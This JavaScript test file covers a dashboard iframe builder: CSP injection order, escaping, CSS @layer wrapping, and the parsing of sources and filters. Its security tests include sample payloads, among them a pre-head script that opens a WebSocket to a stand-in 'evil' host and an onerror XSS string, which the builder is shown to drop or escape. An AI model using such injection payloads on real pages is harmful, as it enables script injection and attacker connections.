import { test } from "node:test";
import assert from "node:assert/strict";
import vm from "node:vm";
import {
	buildSrcdoc,
	parseSourcesBlock,
	parseFiltersBlock,
	CSP_META,
	RUNTIME_JS,
	ECHARTS_THEME_JS,
} from "./dashboardSrcdoc.js";

// A stable marker that only appears where the runtime was inlined.
const RUNTIME_MARK = "window.jarvis = {";

// Every case is re-wrapped in OUR shell; author head/body inner is extracted,
// the CSP meta is always the literal first head child, and author content only
// ever lands inside <head>/<body> AFTER our runtime.
test("full document with <head>: re-wrapped, CSP first, head/body inner preserved", () => {
	const out = buildSrcdoc(
		"<!DOCTYPE html><html><head><title>t</title></head><body>USER</body></html>",
		{}
	);
	const head = out.indexOf("<head>");
	assert.ok(out.startsWith("<!DOCTYPE html><html"));
	// CSP is the FIRST head child (immediately after the opening head tag)
	assert.equal(out.indexOf(CSP_META), head + "<head>".length);
	// author head + body content are preserved, but AFTER the runtime
	assert.ok(out.includes("<title>t</title>"));
	assert.ok(out.includes("<body>USER</body>"));
	assert.ok(out.indexOf(RUNTIME_MARK) < out.indexOf("<title>t</title>"));
	assert.ok(out.indexOf(RUNTIME_MARK) < out.indexOf("USER"));
});

test("<html> but no <head>: re-wrapped, CSP first, body preserved", () => {
	const out = buildSrcdoc('<html lang="en"><body>USER</body></html>', {});
	const head = out.indexOf("<head>");
	assert.ok(out.startsWith("<!DOCTYPE html><html"));
	assert.equal(out.indexOf(CSP_META), head + "<head>".length);
	assert.ok(out.includes("<body>USER</body>"));
	assert.ok(out.indexOf("</head>") < out.indexOf("USER"));
	assert.ok(out.indexOf(RUNTIME_MARK) < out.indexOf("USER"));
});

test("fragment: doctype stripped, skeleton wrap, charset present, CSP first", () => {
	const out = buildSrcdoc("<!doctype html>\n<div>USER</div>", {});
	assert.ok(out.startsWith("<!DOCTYPE html><html"));
	// the leading user doctype was stripped (only our own remains)
	assert.equal(out.match(/<!doctype/gi).length, 1);
	const head = out.indexOf("<head>");
	assert.equal(out.indexOf(CSP_META), head + "<head>".length);
	// charset comes right after the CSP
	assert.equal(out.indexOf('<meta charset="utf-8">'), head + "<head>".length + CSP_META.length);
	assert.ok(out.includes("<body><div>USER</div></body>"));
	assert.ok(out.indexOf(RUNTIME_MARK) < out.indexOf("USER"));
});

test("charset is always present (fragment or full doc, since we always wrap)", () => {
	assert.ok(
		buildSrcdoc("<html><head></head><body></body></html>", {}).includes(
			'<meta charset="utf-8">'
		)
	);
	assert.ok(buildSrcdoc("<div>x</div>", {}).includes('<meta charset="utf-8">'));
});

test("SECURITY: a <script> before <head> is dropped, never runs pre-CSP", () => {
	// The exploit: author markup before <head> executes during 'before head'
	// parsing, BEFORE our injected CSP meta. We must drop it entirely.
	const evil =
		'<html><script>window.__PWNED=new WebSocket("wss://evil/x")</script>' +
		"<head><title>ok</title></head><body>USER</body></html>";
	const out = buildSrcdoc(evil, {});
	const csp = out.indexOf(CSP_META);
	// the malicious pre-head script must not survive at all
	assert.ok(!out.includes("__PWNED"), "pre-head script must be dropped");
	assert.ok(!out.includes('new WebSocket("wss://evil/x")'));
	// and nothing whatsoever precedes the CSP except our own shell head
	assert.ok(out.slice(0, csp).indexOf("<script") < 0, "no script before the CSP meta");
	// legitimate head/body content survives (after the runtime)
	assert.ok(out.includes("<title>ok</title>"));
	assert.ok(out.includes("<body>USER</body>"));
});

test("runtime script precedes user markup in all three cases", () => {
	for (const html of [
		"<html><head></head><body><p>USER</p></body></html>",
		"<html><body><p>USER</p></body></html>",
		"<p>USER</p>",
	]) {
		const out = buildSrcdoc(html, {});
		assert.ok(
			out.indexOf(RUNTIME_MARK) < out.indexOf("USER"),
			`runtime after markup for: ${html}`
		);
	}
});

test("</script> in inlined sources is escaped so the wrapper cannot terminate early", () => {
	const evil = 'console.log("</script><img src=x>")';
	const out = buildSrcdoc("<div>ok</div>", { echartsSource: evil });
	assert.ok(out.includes('console.log("<\\/script><img src=x>")'));
	// the only raw </script> occurrences are our own wrapper closers (2 scripts)
	assert.equal(out.match(/<\/script>/g).length, 2);
});

test("runtime itself carries no unescaped </script>", () => {
	assert.ok(!/<\/script/i.test(RUNTIME_JS));
});

test("echarts toggle: absent by default, present (before the runtime) when passed", () => {
	const without = buildSrcdoc("<div></div>", {});
	assert.ok(!without.includes("ECHARTS_SRC"));
	const withE = buildSrcdoc("<div></div>", { echartsSource: "/*ECHARTS_SRC*/" });
	assert.ok(withE.includes("/*ECHARTS_SRC*/"));
	assert.ok(withE.indexOf("/*ECHARTS_SRC*/") < withE.indexOf(RUNTIME_MARK));
	assert.ok(withE.indexOf(CSP_META) < withE.indexOf("/*ECHARTS_SRC*/"));
});

test("theme attribute: set in all cases, replaced when already present", () => {
	// fragment
	assert.ok(buildSrcdoc("<p>x</p>", { dark: true }).includes('<html data-theme="dark">'));
	assert.ok(buildSrcdoc("<p>x</p>", { dark: false }).includes('<html data-theme="light">'));
	// full doc without the attr
	const a = buildSrcdoc("<html><head></head><body></body></html>", { dark: true });
	assert.ok(/<html[^>]*data-theme="dark"[^>]*>/.test(a));
	// existing attr replaced, not duplicated
	const b = buildSrcdoc('<html data-theme="light"><head></head><body></body></html>', {
		dark: true,
	});
	assert.ok(b.includes('data-theme="dark"'));
	assert.ok(!b.includes('data-theme="light"'));
	// html-no-head case too
	const c = buildSrcdoc("<html><body></body></html>", { dark: true });
	assert.ok(/<html[^>]*data-theme="dark"[^>]*>/.test(c));
});

test("parseSourcesBlock: reads the #jarvis-sources block; tolerates absence + bad JSON", () => {
	const html =
		'<div></div><script type="application/json" id="jarvis-sources">' +
		'{"sources":[{"source_name":"overdue","tool":"query","spec":{"q":1}},{"tool":"query"}]}' +
		"</script>";
	const sources = parseSourcesBlock(html);
	assert.equal(sources.length, 1); // the entry without source_name is dropped
	assert.deepEqual(sources[0], { source_name: "overdue", tool: "query", spec: { q: 1 } });
	assert.deepEqual(parseSourcesBlock("<div>none</div>"), []);
	assert.deepEqual(
		parseSourcesBlock('<script type="application/json" id="jarvis-sources">{oops</script>'),
		[]
	);
});

test("parseSourcesBlock: normalizes the LLM tool-call dialect (id / jarvis__ prefix / args.spec)", () => {
	const html =
		'<script type="application/json" id="jarvis-sources">' +
		'{"sources":[' +
		'{"id":"monthly_sales","tool":"jarvis__query","refresh":"view","args":{"spec":{"from":"Sales Invoice"}}},' +
		'{"name":"top5","tool":"jarvis__run_report","args":{"report_name":"Foo","filters":{"a":1}}}' +
		"]}</script>";
	const sources = parseSourcesBlock(html);
	assert.equal(sources.length, 2);
	assert.deepEqual(sources[0], {
		source_name: "monthly_sales",
		tool: "query",
		spec: { from: "Sales Invoice" },
	});
	assert.deepEqual(sources[1], {
		source_name: "top5",
		tool: "run_report",
		spec: { report_name: "Foo", filters: { a: 1 } },
	});
});

test("RUNTIME_JS: contains the same dialect normalization", () => {
	assert.ok(RUNTIME_JS.includes("jarvis__"));
	assert.ok(RUNTIME_JS.includes("s.args"));
});

test("buildSrcdoc: named theme injects vars + JARVIS_THEME and owns data-theme", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	const out = buildSrcdoc("<html><head></head><body><p>x</p></body></html>", {
		theme: THEMES.jarvis,
	});
	assert.ok(out.includes('<style id="jarvis-theme">'));
	assert.ok(out.includes("--jd-bg:"));
	assert.ok(out.includes("window.JARVIS_THEME="));
	assert.ok(out.includes('"name":"jarvis"'));
	assert.ok(/<html[^>]*data-theme="light"/.test(out));
	// theme style must precede the runtime so vars exist before user scripts
	assert.ok(out.indexOf('id="jarvis-theme"') < out.indexOf("window.jarvis ="));
	// a dark theme drives data-theme
	const dark = buildSrcdoc("<p>x</p>", { theme: THEMES.graphite });
	assert.ok(dark.includes('data-theme="dark"'));
	// no theme → legacy dark flag behavior unchanged
	const legacy = buildSrcdoc("<p>x</p>", { dark: true });
	assert.ok(legacy.includes('data-theme="dark"'));
	assert.ok(!legacy.includes("jarvis-theme"));
});

test("parseSourcesBlock: unwraps double-nested spec ({spec:{spec:{...}}})", () => {
	const html =
		'<script type="application/json" id="jarvis-sources">' +
		'{"sources":[{"source_name":"m","tool":"query","spec":{"spec":{"from":"Sales Invoice"}}}]}' +
		"</script>";
	const sources = parseSourcesBlock(html);
	assert.deepEqual(sources[0].spec, { from: "Sales Invoice" });
});

test("@layer: a standard theme wraps author <style> in @layer author and wins via @layer theme", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	const html =
		"<html><head><style>.jd-card{background:#0f172a}</style></head><body><p>x</p></body></html>";
	const out = buildSrcdoc(html, { theme: THEMES.jarvis });
	// The theme block declares layer order author-before-theme; in CSS @layer the
	// LAST-listed layer wins, so `author, theme` => theme beats author regardless
	// of the author's source order or specificity.
	assert.ok(out.includes("@layer author, theme;"), "layer order declaration present");
	assert.ok(out.includes("@layer theme{"), "theme base emitted in @layer theme");
	// the author's own <style> content is wrapped in @layer author (the loser)
	assert.ok(
		out.includes("@layer author{.jd-card{background:#0f172a}}"),
		"author <style> wrapped in @layer author"
	);
	// the theme layer carries the tokens, so a jd-card in @layer theme wins color
	assert.ok(out.indexOf("@layer theme{") < out.indexOf("--jd-bg:"));
});

test("@layer: multiple author <style> blocks are each wrapped; empty ones untouched", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	const html =
		"<head><style>.a{color:var(--jd-ink)}</style></head>" +
		"<body><style></style><style>.b{color:var(--jd-accent)}</style><p>x</p></body>";
	const out = buildSrcdoc(html, { theme: THEMES.insight });
	assert.ok(out.includes("@layer author{.a{color:var(--jd-ink)}}"));
	assert.ok(out.includes("@layer author{.b{color:var(--jd-accent)}}"));
	// an empty <style></style> is left as-is (no pointless @layer author{})
	assert.ok(out.includes("<style></style>"));
});

test("@layer: an UNCLOSED author <style> is still wrapped in @layer author (F2)", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	// no </style>: the browser applies the CSS to EOF, so it must be layered too or
	// it beats @layer theme unlayered. We wrap it AND synthesize a closing tag.
	const out = buildSrcdoc("<body><style>.k{color:#0f172a}</body>", { theme: THEMES.jarvis });
	assert.ok(
		out.includes("@layer author{.k{color:#0f172a}}</style>"),
		"unclosed author style wrapped in @layer author and closed"
	);
	// the theme still declares author-before-theme + emits its own theme layer,
	// so the theme wins the cascade over the now-layered author CSS
	assert.ok(out.includes("@layer author, theme;"), "layer order declaration present");
	assert.ok(out.includes("@layer theme{"), "theme layer still emitted");
});

test("@layer: malformed author CSS with a stray } cannot break out to outrank @layer theme (F#4)", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	// A LEADING stray } would close @layer author{} immediately, leaving .jd-card
	// UNLAYERED and beating @layer theme. The wrapper must NOT emit it unlayered.
	const out = buildSrcdoc("<body><style>}.jd-card{color:var(--jd-negative)}</style></body>", {
		theme: THEMES.jarvis,
	});
	// the theme layer machinery is intact (theme still wins for well-formed CSS)
	assert.ok(out.includes("@layer author, theme;"), "layer order declaration present");
	assert.ok(out.includes("@layer theme{"), "theme layer emitted");
	// the malicious author rule is dropped — never emitted unlayered, so it cannot
	// outrank the theme (and it never rode inside @layer author either)
	assert.ok(
		!out.includes(".jd-card{color:var(--jd-negative)}"),
		"stray-} author rule dropped, not emitted unlayered"
	);
	assert.ok(!/@layer author\{\}/.test(out), "no empty-then-escaped @layer author remains");
	// EXCESS trailing } (closes @layer author early, then .after would be unlayered)
	const out2 = buildSrcdoc(
		"<body><style>.evil{color:var(--jd-negative)}} .after{color:var(--jd-accent)}</style></body>",
		{ theme: THEMES.jarvis }
	);
	assert.ok(!out2.includes("@layer author{.evil"), "excess-} block not wrapped");
	assert.ok(!/\}\s*\.after\s*\{/.test(out2), "nothing left unlayered after the excess }");
	// a WELL-FORMED author block under the same theme is still wrapped + layered
	const ok = buildSrcdoc("<body><style>.jd-card{color:#0f172a}</style></body>", {
		theme: THEMES.jarvis,
	});
	assert.ok(
		ok.includes("@layer author{.jd-card{color:#0f172a}}"),
		"well-formed CSS still wrapped"
	);
});

test("@layer: Custom (bespoke) theme does NOT wrap author styles — author design wins", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	const html = "<style>.jd-card{background:#0f172a}</style><p>x</p>";
	const out = buildSrcdoc(html, { theme: THEMES.custom });
	// author CSS stays unlayered (unwrapped) so the bespoke look wins
	assert.ok(out.includes(".jd-card{background:#0f172a}"));
	assert.ok(!out.includes("@layer author{"), "no author layer for bespoke");
	assert.ok(!out.includes("@layer theme{"), "no theme layer for bespoke");
	// tokens are still injected (unlayered) so var(--jd-*) resolves, and the
	// palette global is present
	assert.ok(out.includes("--jd-bg:"));
	assert.ok(out.includes('"name":"custom"'));
});

test("@layer: no-theme (legacy dark flag) path is unchanged — no layers, no theme block", () => {
	const out = buildSrcdoc("<style>.a{color:red}</style><p>x</p>", { dark: true });
	assert.ok(!out.includes("@layer"), "no @layer without a theme");
	assert.ok(!out.includes("jarvis-theme"));
	assert.ok(out.includes(".a{color:red}"), "author style passed through verbatim");
	assert.ok(out.includes('data-theme="dark"'));
});

test("@layer: a quoted `>` in a <style> attribute cannot escape @layer author (DR2-2)", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	// The exploit: `<style data-x=">">.jd-card{…}</style>` is valid HTML — the `>`
	// sits INSIDE a quoted attribute, so the start tag really ends at the LAST `>`.
	// The prior `<style[^>]*>` regex stopped at the first (quoted) `>`, wrapping it
	// as `<style data-x=">@layer author{">.jd-card{…}` and leaving `.jd-card`
	// UNLAYERED, outranking `@layer theme`. The scan-based wrapper keeps it layered.
	const html = '<style data-x=">">.jd-card{background:var(--jd-negative)}</style>';
	const out = buildSrcdoc(html, { theme: THEMES.jarvis });
	// the author CSS is wrapped in @layer author with the quoted attribute intact
	assert.ok(
		out.includes(
			'<style data-x=">">@layer author{.jd-card{background:var(--jd-negative)}}</style>'
		),
		"quoted-> style content wrapped in @layer author"
	);
	// the old-regex escape (layer opener spliced into the attribute, `.jd-card`
	// left unlayered) must NOT appear
	assert.ok(
		!out.includes('data-x=">@layer author{'),
		"attribute value not mistaken for tag end"
	);
	assert.ok(out.includes("@layer author, theme;"), "layer order declaration present");
});

test("@layer: an UNQUOTED-attribute <style> is still wrapped (scan parity)", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	const out = buildSrcdoc("<style data-k=v>.a{color:var(--jd-ink)}</style>", {
		theme: THEMES.insight,
	});
	assert.ok(out.includes("<style data-k=v>@layer author{.a{color:var(--jd-ink)}}</style>"));
});

// DR3-1: a literal "<style" that is NOT a real start tag (inside an attribute
// value, a <script>/<textarea> body, or a comment) must not desync the wrapper.
// The prior hand-scanner searched for "<style" from the DATA position and could
// treat a fake one as a start tag, swallowing the REAL "</style>" and leaving the
// real rule UNLAYERED (outranking @layer theme). The tokenizer-state walk keeps
// every real <style> layered regardless.
const REAL = ".jd-card{background:var(--jd-negative)}";

test("@layer DR3-1: a fake <style> in an ATTRIBUTE cannot desync — real rule stays layered", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	const html = `<div data-x="<style>"></div><style>${REAL}</style>`;
	const out = buildSrcdoc(html, { theme: THEMES.jarvis });
	assert.ok(out.includes(`@layer author{${REAL}}`), "real <style> wrapped in @layer author");
	// the attribute-borne "<style" is part of the <div> tag, never its own token
	assert.ok(out.includes('<div data-x="<style>">'), "attribute value preserved intact");
	// the real rule is NEVER emitted bare (unlayered), which would outrank @layer theme
	assert.ok(
		!out.includes(`>${REAL}`) && !out.includes(`}${REAL}`),
		"real rule not left unlayered"
	);
	assert.ok(out.includes("@layer author, theme;"), "layer order declaration present");
});

test("@layer DR3-1: a fake <style>/</style> inside a <script> body is skipped — real rule stays layered", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	const html = `<script>var s="</style><style>evil{}";</script><style>${REAL}</style>`;
	const out = buildSrcdoc(html, { theme: THEMES.jarvis });
	assert.ok(
		out.includes(`@layer author{${REAL}}`),
		"real <style> after the script stays wrapped"
	);
	// the script body's fake CSS is never wrapped as author CSS
	assert.ok(!out.includes("@layer author{evil{}"), "fake in-script style not wrapped");
	assert.ok(out.includes('var s="</style><style>evil{}";'), "script body preserved verbatim");
});

test("@layer DR3-1: attribute + script + comment fakes together, then a real style — still layered", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	const html =
		`<div title="<style>x{}</style>"></div>` +
		`<script>document.write("<style>y{}</style>")</script>` +
		`<!-- <style>z{}</style> -->` +
		`<style>${REAL}</style>`;
	const out = buildSrcdoc(html, { theme: THEMES.jarvis });
	assert.ok(out.includes(`@layer author{${REAL}}`), "real rule stays layered past every fake");
	for (const fake of ["x{}", "y{}", "z{}"]) {
		assert.ok(
			!out.includes(`@layer author{${fake}}`),
			`fake ${fake} not wrapped as author CSS`
		);
	}
});

test("@layer DR3-1: an abrupt-closing empty comment <!--> does not swallow the real style", async () => {
	const { THEMES } = await import("./dashboardThemes.js");
	// <!--> is a COMPLETE empty comment in HTML; the <style> after it is REAL, so it
	// must be wrapped (a naive scan-to-`-->` would skip to EOF and miss it).
	const out = buildSrcdoc(`<!--><style>${REAL}</style>`, { theme: THEMES.jarvis });
	assert.ok(out.includes(`@layer author{${REAL}}`), "real style after <!--> stays layered");
});

// ── declared filters (#jarvis-filters) ────────────────────────────────────────
test("parseFiltersBlock: returns [] without a block", () => {
	assert.deepEqual(parseFiltersBlock("<h1>x</h1>"), []);
});

test("parseFiltersBlock: parses declared filters and normalises defaults", () => {
	const html =
		'<script type="application/json" id="jarvis-filters">' +
		'{"filters":[{"fieldname":"item","label":"Item","fieldtype":"Link","options":"Item"}]}' +
		"</script>";
	assert.deepEqual(parseFiltersBlock(html), [
		{
			fieldname: "item",
			label: "Item",
			fieldtype: "Link",
			options: "Item",
			default: "",
			reqd: 0,
		},
	]);
});

test("parseFiltersBlock: returns [] on malformed JSON (the server rejects it on save)", () => {
	assert.deepEqual(parseFiltersBlock('<script id="jarvis-filters">{nope</script>'), []);
});

test("RUNTIME renderError: FilterRequired surfaces the server's message; other codes stay generic", () => {
	// String-level (same convention as the other RUNTIME_JS assertions above,
	// e.g. the export pixelRatio test below) - this file runs under node --test,
	// DOM-free by design, so there is no harness that executes RUNTIME_JS in a
	// real document. spec §5: a FilterRequired rejection's server-composed
	// message ("Pick a value for <label> to load this data.") must reach the
	// tile; every other non-permission code must stay the fixed generic string
	// so internal error text never reaches a viewer.
	assert.ok(RUNTIME_JS.includes('err.code === "FilterRequired"'), "branches on FilterRequired");
	assert.ok(
		/err\.message\s*\|\|\s*"Pick a value to load this data\."/.test(RUNTIME_JS),
		"uses err.message with a safe fallback for FilterRequired"
	);
	assert.ok(
		RUNTIME_JS.includes('"Couldn\'t load this data"'),
		"non-permission, non-FilterRequired codes keep the fixed generic string"
	);
});

// ── export scaling for large dashboards (fix/dashboard-pdf-export-scale) ──────
test("export: RUNTIME caps pixelRatio for large dashboards and heartbeats progress", () => {
	// String-level (same convention as the other RUNTIME_JS assertions); the
	// re-arm behavior is exercised in DashboardCanvas.spec.js.
	assert.ok(RUNTIME_JS.includes("totalArea"), "sums content area to decide pixelRatio");
	assert.ok(
		/totalArea\s*>\s*3000000/.test(RUNTIME_JS),
		"drops to 1x past a large-area threshold"
	);
	assert.ok(RUNTIME_JS.includes("export:progress"), "posts a per-slide progress heartbeat");
});

test("ECharts default theme: init(el) gets the theme palette, an explicit theme wins", () => {
	const calls = { reg: [], init: [] };
	const echarts = {
		registerTheme: (n, o) => calls.reg.push([n, o]),
		init: (...a) => calls.init.push(a),
	};
	const palette = ["#383838", "#5d78d1"];
	const win = { JARVIS_THEME: { name: "jarvis", palette }, echarts };
	new Function("window", ECHARTS_THEME_JS)(win);
	assert.deepEqual(calls.reg, [["jarvis-jarvis", { color: palette }]]);
	win.echarts.init("el");
	win.echarts.init("el", "dark");
	win.echarts.init("el", null, { renderer: "svg" });
	win.echarts.init("el", "");
	win.echarts.init("el", false);
	win.echarts.init("el", { color: ["#111"] });
	assert.deepEqual(calls.init, [
		["el", "jarvis-jarvis"],
		["el", "dark"],
		["el", "jarvis-jarvis", { renderer: "svg" }],
		["el", "jarvis-jarvis"],
		["el", "jarvis-jarvis"],
		["el", { color: ["#111"] }],
	]);
	assert.ok(RUNTIME_JS.includes("registerTheme"));
	assert.ok(!/<\/script/i.test(RUNTIME_JS));
});

test("ECharts default theme: no-op without echarts or a theme", () => {
	new Function("window", ECHARTS_THEME_JS)({});
	new Function("window", ECHARTS_THEME_JS)({ JARVIS_THEME: { palette: ["#fff"] } });
});

// Pull asRows out of the runtime text and run it (the runtime itself needs a
// browser, so there is no harness that executes all of RUNTIME_JS).
function loadAsRows() {
	const m = RUNTIME_JS.match(/function asRows\([^)]*\) \{[\s\S]*?\n\t\}/);
	assert.ok(m, "asRows is in the runtime");
	return new Function(`${m[0]}; return asRows;`)();
}

test("asRows: run_report {columns, rows} is a rows array that also has .rows/.columns", () => {
	const asRows = loadAsRows();
	const out = asRows({ columns: [{ fieldname: "a" }], rows: [{ a: 1 }, { a: 2 }] });
	assert.ok(Array.isArray(out));
	assert.equal(out.filter((x) => x.a > 1).length, 1);
	const { rows, columns } = out;
	assert.equal(rows, out);
	assert.deepEqual(columns, [{ fieldname: "a" }]);
	assert.deepEqual(Object.keys(out), ["0", "1"]);
	assert.equal(JSON.stringify(out), '[{"a":1},{"a":2}]');
});

test("asRows: query/get_list arrays and non-report values are unchanged", () => {
	const asRows = loadAsRows();
	const arr = [{ a: 1 }];
	assert.equal(asRows(arr), arr);
	assert.ok(!("rows" in arr));
	assert.equal(asRows(null), null);
	assert.equal(asRows(5), 5);
	assert.deepEqual(asRows({ columns: [] }), { columns: [] });
});

// The canvas posts the reply with postMessage; structuredClone is the same
// algorithm, and it drops non-index array properties, so `complete` rides on
// the message and asRows re-attaches it.
function receive(reply) {
	const msg = structuredClone({ jarvis: 1, type: "data:result", id: "1", ok: true, ...reply });
	return loadAsRows()(msg.rows, msg.complete);
}

for (const complete of [false, true]) {
	test(`asRows: a query/get_list array gets complete=${complete} (hidden) and no .columns`, () => {
		const out = receive({ rows: [{ a: 1 }], complete });
		assert.equal(out.complete, complete);
		assert.deepEqual(Object.keys(out), ["0"]);
		assert.equal(JSON.stringify(out), '[{"a":1}]');
		assert.equal(out.columns, undefined);
		assert.ok(!("rows" in out));
	});
}

test("asRows: an array whose message carries no complete leaves it undefined", () => {
	const out = receive({ rows: [{ a: 1 }] });
	assert.equal(out.complete, undefined);
	assert.ok(!("complete" in out));
});

test("asRows: a run_report payload keeps .rows/.columns and gets complete (hidden)", () => {
	const out = receive({
		rows: { columns: [{ fieldname: "a" }], rows: [{ a: 1 }] },
		complete: false,
	});
	assert.equal(out.complete, false);
	assert.equal(out.rows, out);
	assert.deepEqual(out.columns, [{ fieldname: "a" }]);
	assert.deepEqual(Object.keys(out), ["0"]);
	assert.equal(JSON.stringify(out), '[{"a":1}]');
	assert.equal(receive({ rows: { columns: [], rows: [] }, complete: true }).complete, true);
});

test("asRows: a run_report payload without complete leaves it undefined", () => {
	const out = receive({ rows: { columns: [], rows: [] } });
	assert.ok(!("complete" in out));
});

// ── jarvis.filters(): the applied filter values, written into the srcdoc ──────
// The runtime needs a browser, so run the inlined <script> blocks of a real
// buildSrcdoc output in a bare vm context with just enough window/document.
function bootSrcdoc(doc) {
	const posted = [];
	const sandbox = {
		document: {
			readyState: "loading",
			addEventListener() {},
			getElementById: () => null,
		},
		setTimeout,
		clearTimeout,
	};
	sandbox.window = sandbox;
	sandbox.parent = { postMessage: (m) => posted.push(m) };
	sandbox.addEventListener = () => {};
	vm.createContext(sandbox);
	const scripts = [...doc.matchAll(/<script>([\s\S]*?)<\/script>/g)].map((m) => m[1]);
	for (const code of scripts) vm.runInContext(code, sandbox);
	return { jarvis: sandbox.jarvis, posted, scripts, win: sandbox };
}

// The vm realm has its own Object.prototype; compare through a JSON round trip.
const plain = (v) => JSON.parse(JSON.stringify(v));

const COMPANY = { company: { value: "Acme Ltd", label: "Acme Limited" } };

test("filters: the applied values and labels are written into the srcdoc as JSON", () => {
	const doc = buildSrcdoc("<div>x</div>", { filters: COMPANY });
	assert.ok(doc.includes(JSON.stringify(COMPANY)));
});

test("filters: `<` is escaped so no value can close the script tag", () => {
	const doc = buildSrcdoc("<div>x</div>", {
		filters: { company: { value: "A<B", label: "A<B" } },
	});
	assert.ok(doc.includes("A\\u003cB"));
	assert.ok(!doc.includes("A<B"));
});

test("filters: U+2028 and U+2029 are escaped", () => {
	const doc = buildSrcdoc("<div>x</div>", {
		filters: { company: { value: "a\u2028b\u2029c", label: "x" } },
	});
	assert.ok(!doc.includes("\u2028") && !doc.includes("\u2029"));
	assert.equal(bootSrcdoc(doc).jarvis.filters().company.value, "a\u2028b\u2029c");
});

test("SECURITY: a value that closes the script tag cannot break out and is read back as text", () => {
	const evil = "</script><img src=x onerror=alert(1)>";
	const doc = buildSrcdoc("<div>x</div>", {
		filters: { company: { value: evil, label: evil } },
	});
	assert.ok(!doc.includes("<img"));
	const opens = doc.match(/<script/g).length;
	assert.equal(doc.match(/<\/script>/g).length, opens);
	const { jarvis } = bootSrcdoc(doc);
	assert.equal(jarvis.filters().company.value, evil);
	assert.equal(jarvis.filters().company.label, evil);
});

test("filters: jarvis.filters() answers at boot, before any data message", () => {
	const { jarvis, posted } = bootSrcdoc(buildSrcdoc("<div>x</div>", { filters: COMPANY }));
	assert.deepEqual(plain(jarvis.filters()), COMPANY);
	assert.deepEqual(posted, []);
});

test("filters: jarvis.filters() returns a fresh copy each call", () => {
	const { jarvis } = bootSrcdoc(buildSrcdoc("<div>x</div>", { filters: COMPANY }));
	const first = jarvis.filters();
	first.company.value = "Other";
	first.extra = { value: "1", label: "1" };
	assert.deepEqual(plain(jarvis.filters()), COMPANY);
	assert.notEqual(jarvis.filters(), jarvis.filters());
});

test("filters: jarvis.filters() is {} without declared filters", () => {
	assert.deepEqual(plain(bootSrcdoc(buildSrcdoc("<div>x</div>")).jarvis.filters()), {});
	assert.deepEqual(
		plain(bootSrcdoc(buildSrcdoc("<div>x</div>", { filters: {} })).jarvis.filters()),
		{}
	);
});

test("filters: the author cannot reach the values through a window global", () => {
	const { win } = bootSrcdoc(buildSrcdoc("<div>x</div>", { filters: COMPANY }));
	assert.equal(
		Object.keys(win).some((k) => /filter/i.test(k)),
		false
	);
});

// ── partial-data note: a cut source whose `complete` the page never read ──────
// A small fake DOM + manual clock around the real runtime, so the 1.5 s idle
// window is exercised without waiting.
function fakeEl(tag) {
	const el = {
		tagName: tag,
		attrs: {},
		style: {},
		parentNode: null,
		text: "",
		detachedWrites: 0, // text writes made while the element was not in the document
		setAttribute(k, v) {
			this.attrs[k] = v;
		},
	};
	// Records a text write made while the element is not in the document.
	Object.defineProperty(el, "textContent", {
		get() {
			return this.text;
		},
		set(v) {
			if (!this.parentNode) this.detachedWrites += 1;
			this.text = v;
		},
	});
	return el;
}

function bootRuntime(sourceNames, opts = {}) {
	const posted = [];
	const handlers = {};
	const timers = new Map();
	let tid = 0;
	let now = 0;
	const observers = [];
	const observed = [];
	const makeBody = () => {
		const kids = [];
		const body = {
			kids,
			baseHeight: 0,
			// The content height: a fixed base plus 50 px for each child, so the note adds to it.
			get scrollHeight() {
				return this.baseHeight + 50 * kids.length;
			},
			appendChild(el) {
				el.parentNode = body;
				kids.push(el);
			},
			removeChild(el) {
				kids.splice(kids.indexOf(el), 1);
				el.parentNode = null;
			},
		};
		return body;
	};
	const sourcesJson = JSON.stringify({
		sources: sourceNames.map((n) => ({ source_name: n, tool: "query", spec: {} })),
	});
	const win = {
		document: {
			readyState: "complete",
			body: makeBody(),
			documentElement: {},
			addEventListener() {},
			getElementById: (id) =>
				id === "jarvis-sources" ? { textContent: sourcesJson } : null,
			createElement: fakeEl,
		},
		setTimeout: (fn, ms) => (timers.set(++tid, { fn, at: now + ms }), tid),
		clearTimeout: (id) => timers.delete(id),
		setInterval: () => 0,
		clearInterval() {},
		addEventListener: (type, fn) => (handlers[type] = fn),
		parent: { postMessage: (m) => posted.push(m) },
		MutationObserver: class {
			constructor(cb) {
				this.cb = cb;
				observers.push(this);
			}
			observe(target, options) {
				// The real API throws without childList; the fake does the same.
				if (!options || !options.childList) throw new TypeError("observe needs childList");
				observed.push({ target, options });
			}
		},
	};
	if (opts.noObserver) delete win.MutationObserver;
	win.window = win;
	vm.createContext(win);
	vm.runInContext(RUNTIME_JS, win);
	const advance = (ms) => {
		now += ms;
		for (const [id, t] of [...timers]) {
			if (t.at > now || !timers.has(id)) continue;
			timers.delete(id);
			t.fn();
		}
	};
	// Ask for a source; answer() replies later, so a request can stay in flight.
	const ask = (name) => {
		const promise = win.jarvis.data(name);
		const req = posted.filter((m) => m.type === "data").pop();
		const answer = (rows, complete) => {
			const reply = { jarvis: 1, type: "data:result", id: req.id, ok: true, rows };
			if (complete !== undefined) reply.complete = complete;
			handlers.message({ source: win.parent, data: reply });
			return promise;
		};
		return { answer };
	};
	const load = (name, rows, complete) => ask(name).answer(rows, complete);
	// The page empties its body: every child goes, then the observers fire.
	const replaceBody = () => {
		const b = win.document.body;
		for (const c of b.kids) c.parentNode = null;
		b.kids.length = 0;
		fire();
	};
	// The page swaps in a new body element, as document.body = x does.
	const swapBody = () => {
		win.document.body = makeBody();
		fire();
	};
	// Observers fire, as after a mutation the page made without touching the note.
	const fire = () => {
		for (const o of observers) o.cb();
	};
	return {
		ask,
		load,
		advance,
		handlers,
		posted,
		observed,
		observers,
		api: () => win.jarvis,
		replaceBody,
		swapBody,
		fire,
		get body() {
			return win.document.body;
		},
		get children() {
			return win.document.body ? win.document.body.kids : [];
		},
		// The page has no body element for a while (null), or a body is set back.
		setBody: (b) => {
			win.document.body = b;
		},
		note: () => (win.document.body ? win.document.body.kids[0] : undefined),
	};
}

const IDLE = 1500;
